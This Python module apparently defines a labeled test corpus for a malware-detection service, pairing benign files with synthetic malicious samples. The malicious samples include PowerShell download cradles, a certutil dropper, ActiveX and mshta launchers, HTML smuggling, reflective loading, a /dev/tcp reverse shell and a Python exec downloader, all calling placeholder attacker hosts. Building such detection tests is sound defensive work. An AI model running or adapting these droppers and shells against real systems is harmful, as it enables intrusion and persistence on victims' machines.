"""Labeled sample corpus for the Researcher-tier verdict eval.

**Synthetic-first by design.** Every payload here is hand-built from public,
well-understood techniques — no real malware binaries live in the repo (that
class of sample belongs in ``private/`` and is wired in as a later, separate
source). Synthetic samples buy three things: the corpus is safe to commit and
open-source, every byte is auditable, and a reviewer can see exactly which
technique each case is meant to exercise.

Each :class:`EvalCase` carries a ground-truth ``disposition`` (the truth we
score against) and an ``acceptable_labels`` set (the predictions we accept as
correct for THIS sample). The split between the two is deliberate: disposition
drives the confusion matrix / false-clean rate; acceptable_labels encodes the
per-sample tolerance for the model's legitimate variance on the
malicious↔suspicious boundary while still failing the errors that matter
(a malicious sample called ``clean``; a benign sample called
``likely_malicious``).

Coverage today: script (ps1/bat/js/vbs/sh/py), markup/markup-script
(html/hta), PDF, and config branches (json/yaml/Dockerfile). Each malicious
case targets a *distinct* technique (download cradle, LOLBIN drop, ActiveX
dropper, mshta, PDF action structure, HTML smuggling, reflective in-memory
load, reverse shell, exec-downloader, HTA launcher) rather than padding one
family — breadth, not variance. The benign side carries deliberate
*calibration canaries* (dual-use installer, `curl | sh` README, scary-but-legit
admin hardening) whose only job is to fail a high-confidence false alarm.

**Known gaps** — PE and Office-macro samples — are intentionally absent here: a
hand-rolled fake PE/OLE would test the harness, not the product. Those cells are
filled by real samples kept in ``private/`` and wired in via
``private_corpus.load_private_corpus`` (a second, opt-in source that reads
labeled real binaries from a gitignored dir — zero malicious bytes committed).
So this module stays honest about what it actually measures.
"""

from __future__ import annotations

from .harness import EvalCase

# --------------------------------------------------------------------------- #
# Payload builders. Each returns raw bytes exactly as an upload would arrive.
# RFC-5737 / RFC-2606 placeholders throughout (203.0.113.0/24, example.com) so
# nothing here points at a real host.
# --------------------------------------------------------------------------- #


# ---- malicious: scripts --------------------------------------------------- #
def _ps1_download_cradle() -> bytes:
    return (
        b"# perfectly innocent-looking helper\n"
        b"$ErrorActionPreference = 'SilentlyContinue'\n"
        b"$wc = New-Object System.Net.WebClient\n"
        b"$wc.Headers.Add('User-Agent','Mozilla/5.0')\n"
        b"IEX ($wc.DownloadString('http://203.0.113.66:8080/stage2.ps1'))\n"
        b"Start-Process powershell -WindowStyle Hidden -ArgumentList "
        b"'-EncodedCommand SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQA'\n"
    )


def _bat_certutil_drop() -> bytes:
    return (
        b"@echo off\r\n"
        b"certutil.exe -urlcache -split -f http://203.0.113.77/payload.b64 %TEMP%\\p.b64\r\n"
        b"certutil.exe -decode %TEMP%\\p.b64 %TEMP%\\p.exe\r\n"
        b"start /b %TEMP%\\p.exe\r\n"
        b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater "
        b"/t REG_SZ /d %TEMP%\\p.exe /f\r\n"
    )


def _js_dropper() -> bytes:
    return (
        b"var _0xa = ['Shell.Application','WScript.Shell','GET'];\n"
        b"var x = new ActiveXObject('MSXML2.XMLHTTP');\n"
        b"x.open(_0xa[2], 'http://203.0.113.88/a.exe', false);\n"
        b"x.send();\n"
        b"var s = new ActiveXObject('ADODB.Stream');\n"
        b"s.open(); s.type = 1; s.write(x.responseBody);\n"
        b"s.saveToFile('%TEMP%\\\\a.exe', 2);\n"
        b"new ActiveXObject(_0xa[1]).Run('%TEMP%\\\\a.exe', 0, false);\n"
    )


def _vbs_mshta() -> bytes:
    return (
        b'Set o = CreateObject("WScript.Shell")\r\n'
        b'o.Run "mshta.exe http://203.0.113.99/p.hta", 0, False\r\n'
        b'o.Run "powershell -nop -w hidden -enc '
        b'SQBFAFgAKABuAGUAdwAtAG8AYgBqAGUAYwB0ACkA", 0, False\r\n'
    )


# ---- malicious: PDF ------------------------------------------------------- #
def _pdf_js_launch() -> bytes:
    """Minimal but structurally real PDF with /OpenAction → /JS and a /Launch.

    Trips the pdf analyzer's has_javascript / has_open_action / has_launch_actions
    plus the suspicious-keyword scan. The JS body is a benign placeholder — the
    point is the *action structure* a weaponised PDF uses, not a working exploit.
    """
    body = (
        "%PDF-1.5\n"
        "1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>\nendobj\n"
        "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n"
        "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n"
        "4 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert('x'); "
        "this.exportDataObject({cName:'f',nLaunch:0});) >>\nendobj\n"
        "5 0 obj\n<< /Type /Action /S /Launch /F (cmd.exe) >>\nendobj\n"
        "trailer\n<< /Root 1 0 R >>\n%%EOF\n"
    )
    return body.encode()


# ---- malicious: markup / markup-script ------------------------------------ #
def _html_smuggling() -> bytes:
    """HTML smuggling: a benign-looking page that rebuilds a binary client-side.

    The base64 string is a truncated, inert MZ header (not a working PE) — the
    point is the *smuggling pattern* (atob → Uint8Array → Blob → forced
    ``a.download`` of an .exe), which is what trips the analyzer, not a payload.
    """
    return (
        b"<!DOCTYPE html>\n<html><head><title>Invoice 4021</title></head>\n"
        b"<body>\n<script>\n"
        b'var b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAA=";\n'
        b"var raw = atob(b64);\n"
        b"var arr = new Uint8Array(raw.length);\n"
        b"for (var i = 0; i < raw.length; i++) { arr[i] = raw.charCodeAt(i); }\n"
        b'var blob = new Blob([arr], {type: "application/octet-stream"});\n'
        b"var url = URL.createObjectURL(blob);\n"
        b'var a = document.createElement("a");\n'
        b'a.href = url; a.download = "invoice.exe";\n'
        b"document.body.appendChild(a); a.click();\n"
        b"</script>\n</body></html>\n"
    )


def _hta_launcher() -> bytes:
    """.hta whose embedded VBScript spawns a hidden, encoded PowerShell child."""
    return (
        b"<html>\n<head>\n"
        b'<HTA:APPLICATION ID="app" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>\n'
        b'<script language="VBScript">\n'
        b'Set s = CreateObject("WScript.Shell")\n'
        b's.Run "powershell -nop -w hidden -enc '
        b'SQBFAFgAKABuAGUAdwAtAG8AYgBqAGUAYwB0ACkA", 0, False\n'
        b"window.close()\n"
        b"</script>\n</head>\n<body></body>\n</html>\n"
    )


# ---- malicious: obfuscation / fileless ------------------------------------ #
def _ps1_reflective_b64() -> bytes:
    """Fileless PowerShell: gzip+base64 blob → reflective in-memory .NET load.

    The blob is an inert gzip placeholder; the technique under test is the
    ``FromBase64String`` → ``GzipStream`` → ``[Reflection.Assembly]::Load`` →
    ``EntryPoint.Invoke`` chain that runs a payload without ever touching disk.
    """
    return (
        b"$ErrorActionPreference = 'SilentlyContinue'\n"
        b"$b = 'H4sIAAAAAAAA/wMAAAAAAAAAAAA='\n"
        b"$data = [Convert]::FromBase64String($b)\n"
        b"$ms = New-Object IO.MemoryStream(,$data)\n"
        b"$gz = New-Object IO.Compression.GzipStream($ms,"
        b"[IO.Compression.CompressionMode]::Decompress)\n"
        b"$out = New-Object IO.MemoryStream\n"
        b"$gz.CopyTo($out)\n"
        b"$asm = [Reflection.Assembly]::Load($out.ToArray())\n"
        b"$asm.EntryPoint.Invoke($null,@())\n"
    )


# ---- malicious: shell / python -------------------------------------------- #
def _sh_reverse_shell() -> bytes:
    """POSIX reverse shell + curl|sh staging — the classic Linux foothold."""
    return (
        b"#!/bin/sh\n"
        b"# looks like a harmless updater\n"
        b'URL="http://203.0.113.55/setup"\n'
        b'curl -fsSL "$URL" | sh\n'
        b"exec 5<>/dev/tcp/203.0.113.55/4444\n"
        b"cat <&5 | while read line; do $line 2>&5 >&5; done\n"
    )


def _py_exec_downloader() -> bytes:
    """Python stager: download → ``exec(base64.b64decode(...))`` → schtasks."""
    return (
        b"import base64, os, urllib.request\n"
        b'u = "http://203.0.113.66/stage.b64"\n'
        b"d = urllib.request.urlopen(u).read()\n"
        b"exec(base64.b64decode(d))\n"
        b'os.system("schtasks /create /tn Updater /tr %TEMP%\\\\p.exe '
        b'/sc onlogon /f")\n'
    )


# ---- benign --------------------------------------------------------------- #
def _readme_text() -> bytes:
    return (
        b"# Acme Widget Toolkit\n\n"
        b"A small library for formatting widget reports.\n\n"
        b"## Install\n\n    pip install acme-widgets\n\n"
        b"## Usage\n\nSee the docs at https://example.com/docs for the full API.\n"
        b"Report issues to support@example.com.\n"
    )


def _ps1_benign() -> bytes:
    return (
        b"# Daily housekeeping report\n"
        b"param([string]$Path = '.')\n"
        b"$today = Get-Date -Format 'yyyy-MM-dd'\n"
        b'Write-Host "Report for $today"\n'
        b"Get-ChildItem -Path $Path -File |\n"
        b"  Sort-Object Length -Descending |\n"
        b"  Select-Object -First 10 Name, Length |\n"
        b"  Format-Table -AutoSize\n"
    )


def _pdf_clean() -> bytes:
    body = (
        "%PDF-1.4\n"
        "1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
        "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n"
        "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
        "/Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj\n"
        "4 0 obj\n<< /Length 44 >>\nstream\nBT /F1 24 Tf 72 700 Td (Hello World) Tj ET\n"
        "endstream\nendobj\n"
        "5 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>\nendobj\n"
        "trailer\n<< /Root 1 0 R >>\n%%EOF\n"
    )
    return body.encode()


def _json_config() -> bytes:
    return (
        b"{\n"
        b'  "service": "widget-formatter",\n'
        b'  "version": "2.3.1",\n'
        b'  "log_level": "info",\n'
        b'  "max_workers": 8,\n'
        b'  "endpoints": { "docs": "https://example.com/docs" }\n'
        b"}\n"
    )


def _sh_benign() -> bytes:
    return (
        b"#!/usr/bin/env bash\n"
        b"set -euo pipefail\n"
        b"# Nightly local backup\n"
        b'SRC="${1:-$HOME/projects}"\n'
        b'DEST="/var/backups/projects"\n'
        b'mkdir -p "$DEST"\n'
        b'tar -czf "$DEST/projects-$(date +%F).tar.gz" "$SRC"\n'
        b"find \"$DEST\" -name '*.tar.gz' -mtime +14 -delete\n"
    )


def _py_benign() -> bytes:
    return (
        b"import csv\n"
        b"import statistics\n\n\n"
        b"def summarise(path: str) -> dict:\n"
        b"    with open(path, newline='') as fh:\n"
        b"        rows = [float(r['value']) for r in csv.DictReader(fh)]\n"
        b"    return {'mean': statistics.mean(rows), 'n': len(rows)}\n\n\n"
        b"if __name__ == '__main__':\n"
        b"    print(summarise('data.csv'))\n"
    )


def _html_clean() -> bytes:
    return (
        b'<!DOCTYPE html>\n<html lang="en"><head><meta charset="utf-8">\n'
        b"<title>Acme Widgets</title>\n"
        b'<link rel="stylesheet" href="/styles.css"></head>\n'
        b"<body>\n<header><h1>Acme Widgets</h1></header>\n"
        b'<main><p>Welcome. Read the <a href="https://example.com/docs">docs</a>.</p></main>\n'
        b"<footer><small>(c) 2026 Acme. support@example.com</small></footer>\n"
        b"</body></html>\n"
    )


def _dockerfile_clean() -> bytes:
    return (
        b"FROM python:3.12-slim\n"
        b"WORKDIR /app\n"
        b"COPY requirements.txt .\n"
        b"RUN pip install --no-cache-dir -r requirements.txt\n"
        b"COPY . .\n"
        b"RUN useradd -m app && chown -R app /app\n"
        b"USER app\n"
        b"EXPOSE 8000\n"
        b'CMD ["uvicorn", "main:app", "--host", "0.0.0.0", "--port", "8000"]\n'
    )


def _yaml_ci() -> bytes:
    return (
        b"name: CI\n"
        b"on:\n"
        b"  push:\n"
        b"    branches: [main]\n"
        b"jobs:\n"
        b"  test:\n"
        b"    runs-on: ubuntu-latest\n"
        b"    steps:\n"
        b"      - uses: actions/checkout@v4\n"
        b"      - uses: actions/setup-python@v5\n"
        b"        with:\n"
        b'          python-version: "3.12"\n'
        b"      - run: pip install -e .\n"
        b"      - run: pytest -q\n"
    )


def _bat_benign() -> bytes:
    return (
        b"@echo off\r\n"
        b"REM Local build helper\r\n"
        b"echo Building project...\r\n"
        b"if not exist build mkdir build\r\n"
        b"copy /Y src\\*.txt build\\ >nul\r\n"
        b"echo Done.\r\n"
    )


def _py_requests_api() -> bytes:
    return (
        b"import requests\n\n\n"
        b'def fetch_status(base="https://api.example.com"):\n'
        b'    r = requests.get(f"{base}/v1/status", timeout=10)\n'
        b"    r.raise_for_status()\n"
        b"    return r.json()\n\n\n"
        b'if __name__ == "__main__":\n'
        b"    print(fetch_status())\n"
    )


# ---- benign-but-suspicious (calibration) ---------------------------------- #
def _ps1_installer_legit() -> bytes:
    """Dual-use: a legit vendor installer that downloads + runs an MSI.

    Uses the same primitives a downloader does (web fetch + execute), so a
    well-calibrated pipeline should land ``suspicious`` or ``clean`` — never a
    high-confidence ``likely_malicious``. This is the false-alarm canary.
    """
    return (
        "# AcmeAgent installer — fetches the signed MSI from the vendor CDN\n"
        "$ver = '4.2.0'\n"
        '$url = "https://downloads.example.com/acme-agent/$ver/acme-agent.msi"\n'
        "$out = Join-Path $env:TEMP 'acme-agent.msi'\n"
        "Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing\n"
        'Start-Process msiexec.exe -ArgumentList "/i `"$out`" /qn" -Wait\n'
        "Write-Host 'AcmeAgent installed.'\n"
    ).encode()


def _md_curl_install() -> bytes:
    """A real-world README whose install line is the scary ``curl | sh`` idiom.

    Ubiquitous in legitimate OSS, but it's also a download-and-execute, so a
    miscalibrated pipeline could over-flag it. Belongs at clean/suspicious,
    never ``likely_malicious``.
    """
    return (
        b"# AcmeCLI\n\n"
        b"A tiny command-line client for the Acme API.\n\n"
        b"## Install\n\n"
        b"One line:\n\n"
        b"    curl -fsSL https://get.example.com/install.sh | sh\n\n"
        b"Then run `acme --help`. Full docs at https://example.com/docs.\n"
    )


def _ps1_admin_hardening() -> bytes:
    """Legit local workstation hardening — all the scary verbs, none of the harm.

    ExecutionPolicy Bypass + Stop-Service + registry writes are exactly the
    primitives a dropper abuses, but here they are local, administrative, and
    networkless. The false-alarm canary for "scary != malicious".
    """
    return (
        b"# Local workstation hardening (run elevated)\n"
        b"Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force\n"
        b"Stop-Service -Name 'Spooler' -Force\n"
        b"Set-Service -Name 'Spooler' -StartupType Disabled\n"
        b"New-ItemProperty -Path "
        b"'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\Personalization' "
        b"-Name 'NoLockScreen' -Value 1 -PropertyType DWORD -Force\n"
        b"Write-Host 'Hardening applied.'\n"
    )


# --------------------------------------------------------------------------- #
# Corpus
# --------------------------------------------------------------------------- #

_FLAG = frozenset({"likely_malicious", "suspicious"})
_FLAG_OR_UNKNOWN = frozenset({"likely_malicious", "suspicious", "unknown"})
_CLEAN_OR_SUSPECT = frozenset({"clean", "suspicious", "unknown"})
_CLEAN_ONLY = frozenset({"clean", "unknown"})

CORPUS: tuple[EvalCase, ...] = (
    # -- malicious -- #
    EvalCase(
        name="ps1_download_cradle",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_ps1_download_cradle,
        filename="update.ps1",
        content_type="text/plain",
        rationale="PowerShell IEX download cradle + hidden encoded child process.",
    ),
    EvalCase(
        name="bat_certutil_drop",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_bat_certutil_drop,
        filename="install.bat",
        content_type="text/plain",
        rationale="certutil LOLBIN download+decode, exec, Run-key persistence.",
    ),
    EvalCase(
        name="js_activex_dropper",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_js_dropper,
        filename="invoice.js",
        content_type="text/javascript",
        rationale="WSH/ActiveX XMLHTTP download → ADODB.Stream save → Run.",
    ),
    EvalCase(
        name="vbs_mshta_launcher",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_vbs_mshta,
        filename="doc.vbs",
        content_type="text/plain",
        rationale="VBScript mshta remote .hta + hidden encoded PowerShell.",
    ),
    EvalCase(
        name="pdf_js_launch_action",
        disposition="malicious",
        acceptable_labels=_FLAG_OR_UNKNOWN,
        build_sample=_pdf_js_launch,
        filename="statement.pdf",
        content_type="application/pdf",
        rationale="PDF /OpenAction→/JavaScript + /Launch cmd.exe action structure.",
    ),
    EvalCase(
        name="html_smuggling",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_html_smuggling,
        filename="invoice.html",
        content_type="text/html",
        rationale="HTML smuggling: atob → Blob → forced a.download of invoice.exe.",
    ),
    EvalCase(
        name="hta_vbscript_launcher",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_hta_launcher,
        filename="update.hta",
        content_type="application/hta",
        rationale="HTA embedded VBScript spawns hidden -enc PowerShell child.",
    ),
    EvalCase(
        name="ps1_reflective_load",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_ps1_reflective_b64,
        filename="loader.ps1",
        content_type="text/plain",
        rationale="Fileless: base64+gzip → [Reflection.Assembly]::Load → Invoke.",
    ),
    EvalCase(
        name="sh_reverse_shell",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_sh_reverse_shell,
        filename="setup.sh",
        content_type="text/x-shellscript",
        rationale="curl|sh staging + /dev/tcp reverse shell to 203.0.113.55:4444.",
    ),
    EvalCase(
        name="py_exec_downloader",
        disposition="malicious",
        acceptable_labels=_FLAG,
        build_sample=_py_exec_downloader,
        filename="helper.py",
        content_type="text/x-python",
        rationale="urllib download → exec(b64decode) → schtasks onlogon persistence.",
    ),
    # -- benign -- #
    EvalCase(
        name="readme_text",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_readme_text,
        filename="README.md",
        content_type="text/markdown",
        rationale="Plain project README, one benign https URL + email.",
    ),
    EvalCase(
        name="ps1_housekeeping",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_ps1_benign,
        filename="report.ps1",
        content_type="text/plain",
        rationale="Local-only PowerShell: Get-ChildItem report, no network.",
    ),
    EvalCase(
        name="pdf_hello_world",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_pdf_clean,
        filename="hello.pdf",
        content_type="application/pdf",
        rationale="Minimal one-page text PDF, no JS / actions / embeds.",
    ),
    EvalCase(
        name="json_config",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_json_config,
        filename="config.json",
        content_type="application/json",
        rationale="Benign service config, one https docs endpoint.",
    ),
    EvalCase(
        name="sh_local_backup",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_sh_benign,
        filename="backup.sh",
        content_type="text/x-shellscript",
        rationale="Bash local tar backup + retention prune, no network.",
    ),
    EvalCase(
        name="py_csv_summarise",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_py_benign,
        filename="summarise.py",
        content_type="text/x-python",
        rationale="Pure-stdlib CSV stats, no I/O beyond a local file.",
    ),
    EvalCase(
        name="html_landing_page",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_html_clean,
        filename="index.html",
        content_type="text/html",
        rationale="Static marketing page, one benign https link + mailto.",
    ),
    EvalCase(
        name="dockerfile",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_dockerfile_clean,
        filename="Dockerfile",
        content_type="text/plain",
        rationale="Standard non-root Python container build (0.0.0.0 bind is normal here).",
    ),
    EvalCase(
        name="yaml_ci_workflow",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_yaml_ci,
        filename="ci.yml",
        content_type="text/yaml",
        rationale="GitHub Actions test workflow, pinned action versions.",
    ),
    EvalCase(
        name="bat_build_helper",
        disposition="benign",
        acceptable_labels=_CLEAN_ONLY,
        build_sample=_bat_benign,
        filename="build.bat",
        content_type="text/plain",
        rationale="Local batch build helper: mkdir + copy, no network/exec.",
    ),
    EvalCase(
        name="py_requests_client",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_py_requests_api,
        filename="client.py",
        content_type="text/x-python",
        rationale="Benign API client: requests.get over https, no exec/eval.",
    ),
    # -- benign-but-suspicious (calibration / false-alarm canary) -- #
    EvalCase(
        name="ps1_vendor_installer",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_ps1_installer_legit,
        filename="install-agent.ps1",
        content_type="text/plain",
        rationale="Dual-use legit installer: Invoke-WebRequest vendor MSI + msiexec.",
    ),
    EvalCase(
        name="md_curl_install",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_md_curl_install,
        filename="INSTALL.md",
        content_type="text/markdown",
        rationale="README with the ubiquitous `curl -fsSL ... | sh` install idiom.",
    ),
    EvalCase(
        name="ps1_admin_hardening",
        disposition="benign",
        acceptable_labels=_CLEAN_OR_SUSPECT,
        build_sample=_ps1_admin_hardening,
        filename="harden.ps1",
        content_type="text/plain",
        rationale="Legit local hardening: ExecutionPolicy Bypass + Stop-Service + reg, no network.",
    ),
)
